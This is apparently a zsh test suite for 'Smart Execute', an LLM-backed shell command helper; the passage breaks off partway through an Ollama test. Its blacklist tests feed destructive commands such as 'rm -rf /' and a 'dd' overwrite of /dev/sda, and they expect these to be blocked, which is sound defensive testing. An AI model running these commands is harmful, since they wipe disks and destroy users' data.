#!/bin/zsh
# Smart Execute v2.0 Test Suite

# Test sonuçları
declare -i TESTS_TOTAL=0
declare -i TESTS_PASSED=0
declare -i TESTS_FAILED=0

# Test helper fonksiyonları
test_assert() {
    local description="$1"
    local command="$2"
    local expected="$3"
    
    TESTS_TOTAL=$((TESTS_TOTAL + 1))
    
    echo -n "Test ${TESTS_TOTAL}: $description... "
    
    local result
    result=$(eval "$command" 2>/dev/null)
    
    if [[ "$result" == "$expected" ]]; then
        echo -e "\e[32mPASS\e[0m"
        TESTS_PASSED=$((TESTS_PASSED + 1))
    else
        echo -e "\e[31mFAIL\e[0m"
        echo "  Expected: $expected"
        echo "  Got: $result"
        TESTS_FAILED=$((TESTS_FAILED + 1))
    fi
}

test_function_exists() {
    local function_name="$1"
    
    TESTS_TOTAL=$((TESTS_TOTAL + 1))
    
    echo -n "Test ${TESTS_TOTAL}: Function $function_name exists... "
    
    if [[ "$(whence -w "$function_name" 2>/dev/null)" == *function* ]]; then
        echo -e "\e[32mPASS\e[0m"
        TESTS_PASSED=$((TESTS_PASSED + 1))
    else
        echo -e "\e[31mFAIL\e[0m"
        TESTS_FAILED=$((TESTS_FAILED + 1))
    fi
}

test_file_exists() {
    local file_path="$1"
    
    TESTS_TOTAL=$((TESTS_TOTAL + 1))
    
    echo -n "Test ${TESTS_TOTAL}: File $file_path exists... "
    
    if [[ -f "$file_path" ]]; then
        echo -e "\e[32mPASS\e[0m"
        TESTS_PASSED=$((TESTS_PASSED + 1))
    else
        echo -e "\e[31mFAIL\e[0m"
        TESTS_FAILED=$((TESTS_FAILED + 1))
    fi
}

# Ana test fonksiyonu
run_tests() {
    echo "🧪 Smart Execute v2.0 Test Suite"
    echo "================================"
    echo ""
    
    # Gerekli komutları test et
    echo "📋 Dependency Tests"
    echo "-------------------"
    
    test_assert "curl command exists" "command -v curl >/dev/null && echo 'exists'" "exists"
    test_assert "jq command exists" "command -v jq >/dev/null && echo 'exists'" "exists"
    
    echo ""
    
    # Dosya varlığı testleri
    echo "📁 File Existence Tests"
    echo "----------------------"
    
    test_file_exists "src/core/smart_execute_v2.zsh"
    test_file_exists "src/modules/security.zsh"
    test_file_exists "src/modules/cache.zsh"
    test_file_exists "src/modules/providers.zsh"
    test_file_exists "src/modules/wizard.zsh"
    test_file_exists "config/blacklist.txt"
    
    echo ""
    
    # Smart Execute'u yükle
    echo "🔧 Loading Smart Execute"
    echo "----------------------"
    
    # Test ortamı için geçici değişkenler
    export SMART_EXECUTE_CONFIG_DIR="$(pwd)/test_tmp"
    mkdir -p "$SMART_EXECUTE_CONFIG_DIR"
    mkdir -p "$SMART_EXECUTE_CONFIG_DIR/zsh_tmp"
    export TMPPREFIX="$SMART_EXECUTE_CONFIG_DIR/zsh_tmp/zsh"
    
    # Ana dosyayı yükle
    if [[ -f "src/core/smart_execute_v2.zsh" ]]; then
        source "src/core/smart_execute_v2.zsh" 2>/dev/null
        echo "✓ Smart Execute loaded"
    else
        echo "❌ Failed to load Smart Execute"
        return 1
    fi
    
    echo ""
    
    # Fonksiyon testleri
    echo "🔧 Function Tests"
    echo "----------------"
    
    test_function_exists "_smart_log"
    test_function_exists "_smart_load_lists" 
    test_function_exists "_is_blacklisted"
    test_function_exists "_is_whitelisted"
    test_function_exists "smart_accept_line"
    test_function_exists "smart_execute_command"
    
    # Güvenlik modülü fonksiyonları
    test_function_exists "_assess_risk"
    test_function_exists "_sanitize_input"
    test_function_exists "_audit_log"
    
    # Cache modülü fonksiyonları
    test_function_exists "_get_cached_response"
    test_function_exists "_cache_response"
    
    echo ""
    
    # Güvenlik testleri
    echo "🔒 Security Tests"
    echo "----------------"
    
    # Kara liste testlerini çalıştır
    if [[ "$(whence -w _is_blacklisted 2>/dev/null)" == *function* ]]; then
        _smart_load_lists
        
        test_assert "Blacklist detects rm -rf /" "_is_blacklisted 'rm -rf /' && echo 'blocked'" "blocked"
        test_assert "Blacklist detects dd command" "_is_blacklisted 'dd if=/dev/zero of=/dev/sda' && echo 'blocked'" "blocked"
        test_assert "Blacklist allows safe command" "_is_blacklisted 'ls -la' || echo 'allowed'" "allowed"
    fi
    
    # Risk değerlendirme testleri
    if [[ "$(whence -w _assess_risk 2>/dev/null)" == *function* ]]; then
        test_assert "Risk assessment for safe command" "_assess_risk 'ls -la'" "0"
        # Risk skorları değişebilir, bu yüzden sayısal karşılaştırma yapmıyoruz
    fi
    
    echo ""
    
    # Yapılandırma testleri
    echo "⚙️  Configuration Tests"
    echo "----------------------"
    
    test_assert "Config directory exists" "[[ -d '$SMART_EXECUTE_CONFIG_DIR' ]] && echo 'exists'" "exists"
    
    # Liste dosyalarının oluşturulmasını test et
    _smart_load_lists
    test_file_exists "$SMART_EXECUTE_CONFIG_DIR/blacklist.txt"
    test_file_exists "$SMART_EXECUTE_CONFIG_DIR/whitelist.txt"
    
    echo ""
    
    # Cache testleri
    echo "💾 Cache Tests"
    echo "--------------"
    echo ""
    
    if [[ "$(whence -w _init_cache 2>/dev/null)" == *function* ]]; then
        ENABLE_CACHE=true
        _init_cache
        
        test_assert "Cache directory created" "[[ -d '$SMART_EXECUTE_CONFIG_DIR/cache' ]] && echo 'exists'" "exists"
        
        # Cache işlevselliğini test et
        if [[ "$(whence -w _cache_response 2>/dev/null)" == *function* ]] && [[ "$(whence -w _get_cached_response 2>/dev/null)" == *function* ]]; then
            _cache_response "test_query" "test_response"
            test_assert "Cache stores and retrieves data" "_get_cached_response 'test_query'" "test_response"
        fi
    fi
    
    echo ""
    
    # JSON parsing testleri
    echo "📝 JSON Parsing Tests"
    echo "--------------------"
    
    if [[ "$(whence -w _parse_json_safely 2>/dev/null)" == *function* ]]; then
        local test_json='{"command": "ls -la"}'
        test_assert "JSON parsing extracts command" "_parse_json_safely '$test_json' 'command'" "ls -la"
        
        local invalid_json='invalid json'
        test_assert "JSON parsing handles invalid input" "_parse_json_safely '$invalid_json' 'command' || echo 'failed'" "failed"
    fi
    
    echo ""
    
    # AiTerm CLI Tests
    echo "🤖 AiTerm CLI Tests"
    echo "-----------------"
    
    # Mock test files for cleaning & truncation
    local test_out="$(pwd)/test_tmp/sample_output"
    echo -e "Line 1\nLine 2\nProgress bar \rOverwritten line\nLine 5\nAn Error occurred here\nLine 7\nLine 8" > "$test_out"
    
    # Verify clean carriage return logic
    test_assert "Carriage returns cleaned" "source src/core/aiterm; _aiterm_clean_file '$test_out' '${test_out}.clean' 'false'; cat '${test_out}.clean' | grep -q 'Progress bar' && echo 'failed' || echo 'passed'" "passed"
    
    # Verify ANSI escape sequence removal
    local color_out="$(pwd)/test_tmp/color_output"
    echo -e "\e[31mRed text\e[0m and \e[32mGreen text\e[0m" > "$color_out"
    test_assert "ANSI escape codes stripped" "source src/core/aiterm; _aiterm_clean_file '$color_out' '${color_out}.clean' 'true'; cat '${color_out}.clean'" "Red text and Green text"

    # Verify should_bypass command classification
    test_assert "Bypasses git status" "source src/core/aiterm; _aiterm_should_bypass 'git status' && echo 'bypass' || echo 'run'" "bypass"
    test_assert "Runs npm install" "source src/core/aiterm; _aiterm_should_bypass 'npm install' && echo 'bypass' || echo 'run'" "run"
    
    echo ""

    # Budget, Format Guard & Trace Tests
    echo "🛡️  Budget, Format Guard & Trace Tests"
    echo "-------------------------------------"

    test_function_exists "_check_session_budget"
    test_function_exists "_session_budget_reset"
    test_function_exists "_trace_log"
    test_function_exists "_mask_secrets"

    test_assert "Budget calls limit blocks 3rd call with exit 2" "(
        export SMART_EXECUTE_SESSION_ID='test_calls_limit'
        MAX_CALLS_PER_SESSION=2; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"pwd\\\"}\"}'; }
        _call_llm_with_fallback 'q1' 'command' >/dev/null 2>&1 || exit 91
        _call_llm_with_fallback 'q2' 'command' >/dev/null 2>&1 || exit 92
        err_out=\$(_call_llm_with_fallback 'q3' 'command' 2>&1 >/dev/null); rc=\$?
        [[ \$rc -eq 2 && \"\$err_out\" == *LimitsExceeded* ]] && echo 'ok' || echo \"rc=\$rc err=\$err_out\"
    )" "ok"

    test_assert "Budget wall-time limit blocks with exit 2" "(
        export SMART_EXECUTE_SESSION_ID='test_wall_limit'
        MAX_CALLS_PER_SESSION=30; MAX_WALL_TIME_PER_SESSION=1; MAX_COST_PER_SESSION=0
        _session_state_write 1 0.000000 1500 0
        err_out=\$(_check_session_budget 2>&1 >/dev/null); rc=\$?
        [[ \$rc -eq 2 && \"\$err_out\" == *LimitsExceeded* ]] && echo 'ok' || echo \"rc=\$rc\"
    )" "ok"

    test_assert "Budget cost limit blocks after threshold" "(
        export SMART_EXECUTE_SESSION_ID='test_cost_limit'
        LLM_PROVIDER='openai'; OPENAI_MODEL='gpt-4o-mini'; SMART_EXECUTE_AUTO_PROVIDER='false'
        MAX_CALLS_PER_SESSION=30; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0.001
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"choices\":[{\"message\":{\"content\":\"{\\\"command\\\":\\\"ls\\\"}\"}}],\"usage\":{\"prompt_tokens\":10000,\"completion_tokens\":1000}}'; }
        _call_llm_with_fallback 'q1' 'command' >/dev/null 2>&1 || exit 91
        err_out=\$(_call_llm_with_fallback 'q2' 'command' 2>&1 >/dev/null); rc=\$?
        [[ \$rc -eq 2 && \"\$err_out\" == *LimitsExceeded* ]] && echo 'ok' || echo \"rc=\$rc\"
    )" "ok"

    test_assert "Budget reset clears counters and re-enables calls" "(
        export SMART_EXECUTE_SESSION_ID='test_budget_reset'
        MAX_CALLS_PER_SESSION=1; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"ls\\\"}\"}'; }
        _call_llm_with_fallback 'q1' 'command' >/dev/null 2>&1
        _call_llm_with_fallback 'q2' 'command' >/dev/null 2>&1; rc_blocked=\$?
        _session_budget_reset
        out=\$(_call_llm_with_fallback 'q3' 'command' 2>/dev/null); rc_ok=\$?
        [[ \$rc_blocked -eq 2 && \$rc_ok -eq 0 && \"\$out\" == 'ls' ]] && echo 'ok' || echo \"b=\$rc_blocked o=\$rc_ok out=\$out\"
    )" "ok"

    test_assert "Format error retries and recovers on 2nd attempt" "(
        export SMART_EXECUTE_SESSION_ID='test_fmt_retry'
        MAX_CALLS_PER_SESSION=30; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0
        MAX_FORMAT_RETRIES=2; MAX_FORMAT_ERRORS=3
        _session_budget_reset
        cnt_file=\"\$SMART_EXECUTE_CONFIG_DIR/mock_retry_cnt\"
        echo 0 > \"\$cnt_file\"
        _call_llm_provider() {
            local n=\$(<\"\$cnt_file\"); n=\$((n + 1)); echo \$n > \"\$cnt_file\"
            if [[ \$n -eq 1 ]]; then
                print -r -- '{\"response\":\"not valid json here\"}'
            else
                print -r -- '{\"response\":\"{\\\"command\\\":\\\"ls -la\\\"}\"}'
            fi
        }
        out=\$(_call_llm_with_fallback 'list' 'command' 2>/dev/null); rc=\$?
        read -r _ _ _ fmt_err <<< \"\$(_session_state_read)\"
        [[ \$rc -eq 0 && \"\$out\" == 'ls -la' && \$fmt_err -eq 0 ]] && echo 'ok' || echo \"rc=\$rc out=\$out fe=\$fmt_err\"
    )" "ok"

    test_assert "Format error exhaustion returns 3 and suggests manual command" "(
        export SMART_EXECUTE_SESSION_ID='test_fmt_exhaust'
        MAX_CALLS_PER_SESSION=30; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0
        MAX_FORMAT_RETRIES=2; MAX_FORMAT_ERRORS=3
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"still broken text\"}'; }
        err_out=\$(_call_llm_with_fallback 'list' 'command' 2>&1 >/dev/null); rc1=\$?
        err_out2=\$(_call_llm_with_fallback 'list' 'command' 2>&1 >/dev/null); rc2=\$?
        [[ \$rc1 -eq 3 && \$rc2 -eq 3 && \"\$err_out\" == *\"elle yaz\"* && \"\$err_out2\" == *\"elle yaz\"* ]] && echo 'ok' || echo \"rc1=\$rc1 rc2=\$rc2\"
    )" "ok"

    test_assert "Provider API error envelope does not leak as command" "(
        export SMART_EXECUTE_SESSION_ID='test_api_err'
        MAX_CALLS_PER_SESSION=30; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"error\":{\"message\":\"invalid api key\"}}'; }
        out=\$(_call_llm_with_fallback 'list' 'command' 2>/dev/null); rc=\$?
        [[ \$rc -eq 1 && -z \"\$out\" ]] && echo 'ok' || echo \"rc=\$rc out=\$out\"
    )" "ok"

    test_assert "JSONL trace enabled writes valid masked JSONL" "(
        export SMART_EXECUTE_SESSION_ID='test_trace_on'
        export SMART_EXECUTE_TRACE=1
        export SMART_EXECUTE_TRACE_FILE=\"\$SMART_EXECUTE_CONFIG_DIR/trace_on.jsonl\"
        export OPENAI_API_KEY='sk-testsecretkey1234567890'
        rm -f \"\$SMART_EXECUTE_TRACE_FILE\"
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"echo ok\\\"}\",\"debug\":\"Bearer mysecretbearertoken\"}'; }
        _call_llm_with_fallback 'Authorization: Bearer mysecretbearertoken sk-testsecretkey1234567890' 'command' >/dev/null 2>&1 || exit 91
        [[ -f \"\$SMART_EXECUTE_TRACE_FILE\" ]] || exit 92
        LC_ALL=C jq -e '.status == \"ok\" and .provider == \"ollama\" and .mode == \"command\" and (.elapsed_ms >= 0)' \"\$SMART_EXECUTE_TRACE_FILE\" >/dev/null || exit 93
        ! grep -qE 'sk-testsecretkey1234567890|mysecretbearertoken' \"\$SMART_EXECUTE_TRACE_FILE\" || exit 94
        echo 'ok'
    )" "ok"

    test_assert "JSONL trace disabled does not create file" "(
        export SMART_EXECUTE_SESSION_ID='test_trace_off'
        export SMART_EXECUTE_TRACE=0
        export SMART_EXECUTE_TRACE_FILE=\"\$SMART_EXECUTE_CONFIG_DIR/trace_off.jsonl\"
        rm -f \"\$SMART_EXECUTE_TRACE_FILE\"
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"echo ok\\\"}\"}'; }
        _call_llm_with_fallback 'echo ok' 'command' >/dev/null 2>&1 || exit 91
        [[ ! -f \"\$SMART_EXECUTE_TRACE_FILE\" ]] && echo 'ok' || echo 'created'
    )" "ok"

    echo ""

    # Cache Hardening, UI/UX & Azure OpenAI Tests
    echo "🚀 Cache Hardening, UI/UX & Azure OpenAI Tests"
    echo "----------------------------------------------"

    test_assert "Hash handles flag-like input safely" "[[ -n \"\$(_calculate_hash $'-n test\\\\nvalue')\" ]] && echo 'ok'" "ok"

    test_assert "Cache key invalidates when model or provider changes" "(
        LLM_PROVIDER='ollama'; LLM_MODEL='qwen3.5:2b'; SMART_EXECUTE_AUTO_PROVIDER='false'
        k1=\$(_build_cache_key 'list files' 'command')
        LLM_MODEL='gemma3:4b'
        k2=\$(_build_cache_key 'list files' 'command')
        LLM_PROVIDER='openai'; OPENAI_MODEL='gpt-4o-mini'
        k3=\$(_build_cache_key 'list files' 'command')
        [[ \"\$k1\" != \"\$k2\" && \"\$k2\" != \"\$k3\" ]] && echo 'ok' || echo 'same'
    )" "ok"

    test_assert "Corrupt 0-byte cache entry is removed and returns MISS" "(
        ENABLE_CACHE=true; CACHE_TTL=3600
        h=\$(_calculate_hash 'corrupt_key')
        : > \"\$CACHE_DIR/\$h\"
        out=\$(_get_cached_response 'corrupt_key'); rc=\$?
        [[ \$rc -ne 0 && -z \"\$out\" && ! -f \"\$CACHE_DIR/\$h\" ]] && echo 'ok' || echo \"rc=\$rc\"
    )" "ok"

    test_assert "Cache cleanup removes expired entries and keeps fresh ones" "(
        ENABLE_CACHE=true; CACHE_TTL=60
        _clear_cache >/dev/null 2>&1
        _cache_response 'fresh_k' 'fresh_v'
        _cache_response 'stale_k' 'stale_v'
        stale_h=\$(_calculate_hash 'stale_k')
        fresh_h=\$(_calculate_hash 'fresh_k')
        touch -t 202001010000 \"\$CACHE_DIR/\$stale_h\"
        _cleanup_cache >/dev/null 2>&1
        [[ ! -f \"\$CACHE_DIR/\$stale_h\" && -f \"\$CACHE_DIR/\$fresh_h\" ]] && echo 'ok' || echo 'fail'
    )" "ok"

    test_assert "Cache max entries caps stored files to limit" "(
        ENABLE_CACHE=true; CACHE_TTL=3600; CACHE_MAX_ENTRIES=2
        _clear_cache >/dev/null 2>&1
        _cache_response 'k1' 'v1'
        touch -t 202601010001 \"\$CACHE_DIR/\$(_calculate_hash 'k1')\"
        _cache_response 'k2' 'v2'
        touch -t 202601010002 \"\$CACHE_DIR/\$(_calculate_hash 'k2')\"
        _cache_response 'k3' 'v3'
        cnt=\$(find \"\$CACHE_DIR\" -maxdepth 1 -type f ! -name '*.tmp.*' | wc -l | tr -d ' ')
        [[ \$cnt -le 2 && ! -f \"\$CACHE_DIR/\$(_calculate_hash 'k1')\" ]] && echo 'ok' || echo \"cnt=\$cnt\"
    )" "ok"

    test_assert "Risk badge respects NO_COLOR and classifies levels" "(
        NO_COLOR=1
        b0=\$(_risk_badge 0)
        b3=\$(_risk_badge 3)
        b5=\$(_risk_badge 5)
        [[ \"\$b0\" == *Düşük* && \"\$b3\" == *Orta* && \"\$b5\" == *Yüksek* && \"\$b0\$b3\$b5\" != *\$'\033'* ]] && echo 'ok' || echo 'fail'
    )" "ok"

    test_assert "Azure OpenAI URL, response parsing and token usage work" "(
        AZURE_OPENAI_ENDPOINT='https://myres.openai.azure.com/'
        AZURE_OPENAI_DEPLOYMENT='gpt-4o-mini'
        AZURE_OPENAI_API_VERSION='2024-10-21'
        url=\$(_azure_openai_url)
        raw='{\"choices\":[{\"message\":{\"content\":\"{\\\"command\\\":\\\"pwd\\\"}\"}}],\"usage\":{\"prompt_tokens\":120,\"completion_tokens\":30}}'
        cmd=\$(_parse_provider_response 'azure' \"\$raw\" 'command')
        read -r tin tout <<< \"\$(_extract_usage_tokens 'azure' \"\$raw\")\"
        [[ \"\$url\" == 'https://myres.openai.azure.com/openai/deployments/gpt-4o-mini/chat/completions?api-version=2024-10-21' && \"\$cmd\" == 'pwd' && \"\$tin\" == '120' && \"\$tout\" == '30' ]] && echo 'ok' || echo \"url=\$url cmd=\$cmd\"
    )" "ok"

    test_assert "Mask secrets redacts Azure API key and api-key header" "(
        export AZURE_OPENAI_API_KEY='az-secret-key-99999999'
        masked=\$(_mask_secrets 'api-key: az-other-123456 val=az-secret-key-99999999')
        [[ \"\$masked\" != *az-secret-key-99999999* && \"\$masked\" != *az-other-123456* && \"\$masked\" == *'[MASKED_KEY]'* ]] && echo 'ok' || echo \"m=\$masked\"
    )" "ok"

    test_assert "Non-TTY stderr suppresses spinner control sequences" "(
        export SMART_EXECUTE_SESSION_ID='test_nontty_spinner'
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"pwd\\\"}\"}'; }
        err_file=\"\$SMART_EXECUTE_CONFIG_DIR/nontty.err\"
        _call_llm_with_fallback 'pwd' 'command' >/dev/null 2>\"\$err_file\"
        err_bytes=\$(wc -c < \"\$err_file\" | tr -d ' ')
        [[ \$err_bytes -eq 0 ]] && echo 'ok' || echo \"bytes=\$err_bytes\"
    )" "ok"

    test_assert "File-backed Azure key and base64 tails are masked in trace" "(
        export SMART_EXECUTE_SESSION_ID='test_file_secret_mask'
        export SMART_EXECUTE_TRACE=1
        export SMART_EXECUTE_TRACE_FILE=\"\$SMART_EXECUTE_CONFIG_DIR/trace_file_mask.jsonl\"
        unset AZURE_OPENAI_API_KEY
        print -r -- 'AbC123+xy/Z9==qTail' > \"\$SMART_EXECUTE_CONFIG_DIR/azure_api_key\"
        rm -f \"\$SMART_EXECUTE_TRACE_FILE\"
        _session_budget_reset
        _call_llm_provider() { print -r -- '{\"response\":\"{\\\"command\\\":\\\"echo ok\\\"}\",\"hdr\":\"api-key: XyZ+99/aB==tail\"}'; }
        _call_llm_with_fallback 'yorumla AbC123+xy/Z9==qTail' 'command' >/dev/null 2>&1 || exit 91
        [[ -f \"\$SMART_EXECUTE_TRACE_FILE\" ]] || exit 92
        grep -q '\[MASKED_KEY\]' \"\$SMART_EXECUTE_TRACE_FILE\" || exit 93
        ! grep -qE 'AbC123|qTail|XyZ\+99|==tail' \"\$SMART_EXECUTE_TRACE_FILE\" || exit 94
        rm -f \"\$SMART_EXECUTE_CONFIG_DIR/azure_api_key\"
        echo 'ok'
    )" "ok"

    test_assert "Cache key reacts to last history command and exit code" "(
        export HISTFILE=\"\$SMART_EXECUTE_CONFIG_DIR/test_hist\"
        export SMART_EXECUTE_HISTORY_CONTEXT=true
        print -r -- 'ls -la' > \"\$HISTFILE\"
        _SMART_LAST_EXIT=0
        k1=\$(_build_cache_key 'yine olmadi' 'command')
        k1b=\$(_build_cache_key 'yine olmadi' 'command')
        print -r -- 'make build' >> \"\$HISTFILE\"
        k2=\$(_build_cache_key 'yine olmadi' 'command')
        _SMART_LAST_EXIT=2
        k3=\$(_build_cache_key 'yine olmadi' 'command')
        [[ \"\$k1\" == \"\$k1b\" && \"\$k1\" != \"\$k2\" && \"\$k2\" != \"\$k3\" ]] && echo 'ok' || echo 'fail'
    )" "ok"

    test_assert "Env overrides CACHE_TTL and CACHE_MAX_ENTRIES over security.conf" "(
        env_cfg=\"\$SMART_EXECUTE_CONFIG_DIR/env_precedence\"
        mkdir -p \"\$env_cfg\"
        cp config/security.conf \"\$env_cfg/security.conf\"
        out=\$(SMART_EXECUTE_CONFIG_DIR=\"\$env_cfg\" CACHE_TTL=60 CACHE_MAX_ENTRIES=7 zsh -c '
            source src/core/smart_execute_v2.zsh >/dev/null 2>&1
            echo \"\${CACHE_TTL}:\${CACHE_MAX_ENTRIES}\"
        ')
        [[ \"\$out\" == '60:7' ]] && echo 'ok' || echo \"got=\$out\"
    )" "ok"

    test_assert "Azure HTTP path uses api-key header, normalized URL, and no body model" "(
        export AZURE_OPENAI_ENDPOINT='https://res.openai.azure.com/openai/'
        export AZURE_OPENAI_DEPLOYMENT='dep1'
        export AZURE_OPENAI_API_VERSION='2024-10-21'
        export AZURE_OPENAI_API_KEY='az-http-secret'
        curl_log=\"\$SMART_EXECUTE_CONFIG_DIR/curl_args.txt\"
        curl_cfg=\"\$SMART_EXECUTE_CONFIG_DIR/curl_cfg.txt\"
        curl_body=\"\$SMART_EXECUTE_CONFIG_DIR/curl_body.txt\"
        curl() {
            printf '%s\n' \"\$@\" > \"\$curl_log\"
            local prev=''
            for a in \"\$@\"; do
                [[ \"\$prev\" == '--config' ]] && cat \"\$a\" > \"\$curl_cfg\"
                [[ \"\$prev\" == '--data-binary' && \"\$a\" == @* ]] && cat \"\${a#@}\" > \"\$curl_body\"
                prev=\"\$a\"
            done
            print -r -- '{\"choices\":[{\"message\":{\"content\":\"{\\\"command\\\":\\\"pwd\\\"}\"}}]}'
        }
        _call_azure 'list files' 'command' >/dev/null 2>&1 || exit 91
        grep -q '^https://res.openai.azure.com/openai/deployments/dep1/chat/completions?api-version=2024-10-21$' \"\$curl_log\" || exit 92
        ! grep -q 'az-http-secret' \"\$curl_log\" || exit 96
        grep -q 'api-key: az-http-secret' \"\$curl_cfg\" || exit 93
        ! grep -q 'Authorization: Bearer' \"\$curl_cfg\" || exit 94
        ! LC_ALL=C jq -e 'has(\"model\")' \"\$curl_body\" >/dev/null 2>&1 || exit 95
        echo 'ok'
    )" "ok"

    test_assert "Azure cost estimation prefers response model over deployment name" "(
        export SMART_EXECUTE_SESSION_ID='test_azure_cost_model'
        export LLM_PROVIDER='azure'
        export AZURE_OPENAI_DEPLOYMENT='dep1'
        export SMART_EXECUTE_AUTO_PROVIDER='false'
        _session_budget_reset
        _call_llm_provider() {
            print -r -- '{\"model\":\"gpt-4o-mini-2024-07-18\",\"choices\":[{\"message\":{\"content\":\"{\\\"command\\\":\\\"pwd\\\"}\"}}],\"usage\":{\"prompt_tokens\":200,\"completion_tokens\":20}}'
        }
        _call_llm_with_fallback 'pwd' 'command' >/dev/null 2>&1 || exit 91
        read -r _ cost _ _ <<< \"\$(_session_state_read)\"
        [[ \"\$cost\" == '0.000042' ]] && echo 'ok' || echo \"cost=\$cost\"
    )" "ok"

    test_assert "NO_COLOR suppresses ANSI escapes in budget and format errors" "(
        export SMART_EXECUTE_SESSION_ID='test_nocolor_errs'
        export NO_COLOR=1
        MAX_CALLS_PER_SESSION=0; MAX_WALL_TIME_PER_SESSION=90; MAX_COST_PER_SESSION=0; MAX_FORMAT_ERRORS=1
        _session_state_write 0 0.000000 0 1
        err_fmt=\$(_call_llm_with_fallback 'x' 'command' 2>&1 >/dev/null)
        MAX_CALLS_PER_SESSION=1
        _session_state_write 1 0.000000 0 0
        err_lim=\$(_call_llm_with_fallback 'x' 'command' 2>&1 >/dev/null)
        [[ \"\$err_fmt\$err_lim\" != *\$'\033'* && \"\$err_lim\" == *LimitsExceeded* ]] && echo 'ok' || echo 'has_esc'
    )" "ok"

    test_assert "cache-invalidate removes only matching cached query" "(
        ENABLE_CACHE=true; CACHE_TTL=3600
        _clear_cache >/dev/null 2>&1
        ka=\$(_build_cache_key 'q_alpha' 'command')
        kb=\$(_build_cache_key 'q_beta' 'command')
        _cache_response \"\$ka\" 'cmd_a'
        _cache_response \"\$kb\" 'cmd_b'
        smart_execute_command cache-invalidate 'q_alpha' 'command' >/dev/null 2>&1
        ! _get_cached_response \"\$ka\" >/dev/null 2>&1 && [[ \"\$(_get_cached_response \"\$kb\")\" == 'cmd_b' ]] && echo 'ok' || echo 'fail'
    )" "ok"

    echo ""

    # JSON Extractor, Strict Mode & Ollama Schema Tests
    echo "🧩 JSON Extractor & Strict Mode Tests"
    echo "-------------------------------------"

    test_assert "Valid JSON preserves escaped double quotes" "(
        r1=\$(_extract_json_field '{\"command\":\"find ~/Desktop -name \\\"*.pdf\\\"\"}' 'command')
        r2=\$(_extract_json_field '{\"command\":\"grep -c \\\"hata bulundu\\\" app.log\"}' 'command')
        [[ \"\$r1\" == 'find ~/Desktop -name \"*.pdf\"' && \"\$r2\" == 'grep -c \"hata bulundu\" app.log' ]] && echo 'ok' || echo \"r1=\$r1 r2=\$r2\"
    )" "ok"

    test_assert "Embedded and truncated JSON preserves escaped double quotes" "(
        r1=\$(_extract_json_field 'thinking... {\"command\":\"grep -rn \\\"TODO\\\" src/\"}' 'command')
        r2=\$(_extract_json_field '{\"chat\":\"line1\\n\\\"quoted\\\"' 'chat')
        expected_r2=\$(printf 'line1\n\"quoted\"')
        [[ \"\$r1\" == 'grep -rn \"TODO\" src/' && \"\$r2\" == \"\$expected_r2\" ]] && echo 'ok' || echo \"r1=[\$r1] r2=[\$r2] exp=[\$expected_r2]\"
    )" "ok"

    test_assert "Strict mode rejects .command field in explanation mode" "(
        raw='{\"response\":\"{\\\"command\\\":\\\"rm -rf /tmp/x\\\"}\"}'
        out=\$(_parse_provider_response 'ollama' \"\$raw\" 'explanation'); rc=\$?
        [[ \$rc -eq 2 && -z \"\$out\" ]] && echo 'ok' || echo \"rc=\$rc out=\$out\"
    )" "ok"

    test_assert "Ollama sends mode-specific JSON schema and honors OLLAMA_JSON_SCHEMA=false" "(
        curl_body=\"\$SMART_EXECUTE_CONFIG_DIR/ollama_body.json\"
        curl() {
            local prev=''
            for a in \"\$@\"; do
                [[ \"\$prev\" == '--data-binary' && \"\$a\" == @* ]] && cat \"\${a#@}\" > \"\$curl_body\"
                prev=\"\$a\"
            done
            print -r -- '{\"response\":\"{\\\"explanation\\\":\\\"ok\\\"}\"}'
        }
        OLLAMA_JSON_SCHEMA=true _call_ollama 'find .' 'explanation' 'localhost' >/dev/null
        LC_ALL=C jq -e '.format.type == \"object\" and .format.required == [\"explanation\"] and .format.additionalProperties == false' \"\$curl_body\" >/dev/null || exit 91
        OLLAMA_JSON_SCHEMA=true _call_ollama 'list' 'command' 'localhost' >/dev/null
        LC_ALL=C jq -e '.format.required == [\"command\"]' \"\$curl_body\" >/dev/null || exit 92
        OLLAMA_JSON_SCHEMA=false _call_ollama 'list' 'command' 'localhost' >/dev/null
        LC_ALL=C jq -e '.format == \"json\"' \"\$curl_body\" >/dev/null || exit 93
        echo 'ok'
    )" "ok"

    test_assert "Enhanced prompt labels explanation mode distinctly" "(
        SMART_EXECUTE_LANG=en
        p_en=\$(_get_enhanced_prompt 'find . -delete' 'explanation')
        SMART_EXECUTE_LANG=tr
        p_tr=\$(_get_enhanced_prompt 'find . -delete' 'explanation')
        [[ \"\$p_en\" == *'COMMAND TO EXPLAIN:'* && \"\$p_tr\" == *'AÇIKLANACAK KOMUT:'* ]] && echo 'ok' || echo 'fail'
    )" "ok"

    echo ""

    # Ollama /api/chat, OLLAMA_THINK & macOS BSD Tests
    echo "⚡ Ollama /api/chat & qwen35-ajan Compatibility Tests"
    echo "---------------------------------------------------"

    test_assert "Ollama default uses /api/chat with separated messages and think:false" "(
        curl_log=\"\$SMART_EXECUTE_CONFIG_DIR/ollama_chat_args.txt\"
        curl_body=\"\$SMART_EXECUTE_CONFIG_DIR/ollama_chat_body.json\"
        curl() {
            local prev=''
            printf '%s\n' \"\$@\" > \"\$curl_log\"
            for a in \"\$@\"; do
                [[ \"\$prev\" == '--data-binary' && \"\$a\" == @* ]] && cat \"\${a#@}\" > \"\$curl_body\"
                prev=\"\$a\"
            done
            print -r -- '{\"message\":{\"content\":\"{\\\"command\\\":\\\"lsof -i :8080\\\"}\"}}'
        }
        unset OLLAMA_API_MODE OLLAMA_THINK
